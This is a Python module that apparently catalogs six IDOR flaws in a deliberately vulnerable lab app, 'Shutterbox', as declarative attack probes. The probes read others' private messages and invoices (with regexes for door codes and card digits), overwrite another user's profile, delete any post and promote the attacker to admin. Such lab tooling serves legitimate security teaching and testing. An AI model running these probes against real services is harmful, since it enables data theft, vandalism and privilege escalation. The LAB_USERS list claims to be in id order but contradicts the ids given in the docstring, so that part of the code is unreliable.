"""
Catalog of the Shutterbox IDOR flaws this tool drives.

Each flaw is a declarative *probe*: the request to replay with a tampered id,
how to tell OPEN from CLOSED from the response, what to loot, the SPA page to
screenshot, and a default CVSS v3.1 vector. The engine interprets these, so all
six flaws run through the same code path.

Seeded ids (no passwords; pick who you act as):
  users:   admin=1 mia=2 leo=3 sam=4 ava=5 eve=6
  posts:   1 mia/public  3 mia/subscribers  8 sam/public  ...
  convos:  1 sam-mia  2 ava-sam(door code)  3 leo-admin
  invoices:1 sam->mia(4242)  2 ava->leo(1881)
"""
from __future__ import annotations

from dataclasses import dataclass, field


@dataclass
class Flaw:
    id: str
    name: str
    method: str                      # GET / PATCH / DELETE
    api_path: str                    # /api/...  ({id} substituted)
    spa_path: str                    # SPA route to screenshot ({id} substituted)
    default_target: int
    proof: str                       # how the engine decides OPEN (see engine._decide)
    cvss_vector: str
    write: bool = False              # PATCH/DELETE: gated behind the safety switch
    body: dict | None = None         # request body for writes ("$MARKER" filled in)
    loot_fields: list[str] = field(default_factory=list)   # dotted paths -> loot lines
    loot_patterns: list[str] = field(default_factory=list)
    nav_from: str | None = None      # dotted path whose value builds the screenshot URL
    nav_template: str | None = None  # e.g. "/u/{v}" used with nav_from
    loot: str = ""                   # one-line description of what a read exposes
    note: str = ""


FLAWS: dict[str, Flaw] = {
    "IDOR-1": Flaw(
        id="IDOR-1", name="Premium content bypass",
        method="GET", api_path="/api/posts/{id}", spa_path="/p/{id}",
        default_target=3, proof="post_unlocked",
        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
        loot_fields=["visibility", "author.username", "caption"],
        loot="a subscriber-only post's caption and image without paying",
        note="GET /api/posts/:id returns locked:false for a subscribers-only post "
             "even when you don't subscribe. Post 3 is mia's premium set.",
    ),
    "IDOR-2": Flaw(
        id="IDOR-2", name="Edit someone else's profile",
        method="PATCH", api_path="/api/users/{id}", spa_path="/u/{id}",
        default_target=2, proof="profile_marker", write=True,
        body={"bio": "$MARKER"},
        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N",
        loot_fields=["username", "bio"],
        nav_from="username", nav_template="/u/{v}",
        loot="write access to another user's profile (here: mia, id 2)",
        note="PATCH /api/users/:id never compares :id with the logged-in user. "
             "We overwrite mia's bio with a proof marker.",
    ),
    "IDOR-3": Flaw(
        id="IDOR-3", name="Delete any post",
        method="DELETE", api_path="/api/posts/{id}", spa_path="/p/{id}",
        default_target=8, proof="deleted", write=True,
        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H",
        loot="delete a post you don't own (here: sam's post, id 8)",
        note="DELETE /api/posts/:id lets any logged-in user delete any post. "
             "This is destructive — reseed the lab afterwards.",
    ),
    "IDOR-4": Flaw(
        id="IDOR-4", name="Read other people's DMs",
        method="GET", api_path="/api/conversations/{id}/messages",
        spa_path="/messages/{id}", default_target=2, proof="dm_nonmember",
        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
        loot_patterns=[r"door code[^\n]*?\d{3,}", r"\b[A-Z]{2,}[-_][A-Z0-9][A-Z0-9-]+\b",
                       r"ticket\s*#?\s*\d+", r"\b\d{4,}\b"],
        loot="private direct messages of a conversation you aren't part of",
        note="GET /api/conversations/:id/messages skips the membership check. "
             "Conversation 2 (ava<->sam) leaks a door code.",
    ),
    "IDOR-5": Flaw(
        id="IDOR-5", name="Other subscribers' invoices",
        method="GET", api_path="/api/invoices/{id}", spa_path="/invoices/{id}",
        default_target=1, proof="invoice_foreign",
        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
        loot_fields=["billingName", "billingAddress", "last4", "amountCents",
                     "subscription.subscriber.username"],
        loot="another subscriber's invoice: billing name, address and card last4",
        note="GET /api/invoices/:id returns any invoice. Invoice 1 is sam's "
             "payment to mia, with name/address/last4.",
    ),
    "IDOR-6": Flaw(
        id="IDOR-6", name="Promote yourself to admin",
        method="PATCH", api_path="/api/admin/users/{id}", spa_path="/settings",
        default_target=6, proof="role_admin", write=True,
        body={"role": "admin"},
        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H",
        loot_fields=["username", "role"],
        loot="escalate your own account to admin",
        note="PATCH /api/admin/users/:id is 'logged-in only' in vuln mode. "
             "Target is auto-set to your own id — you promote yourself.",
    ),
}

# Seeded lab users, in id order.
LAB_USERS = ["eve", "sam", "ava", "mia", "leo", "admin"]
DEFAULT_ATTACKER = "eve"
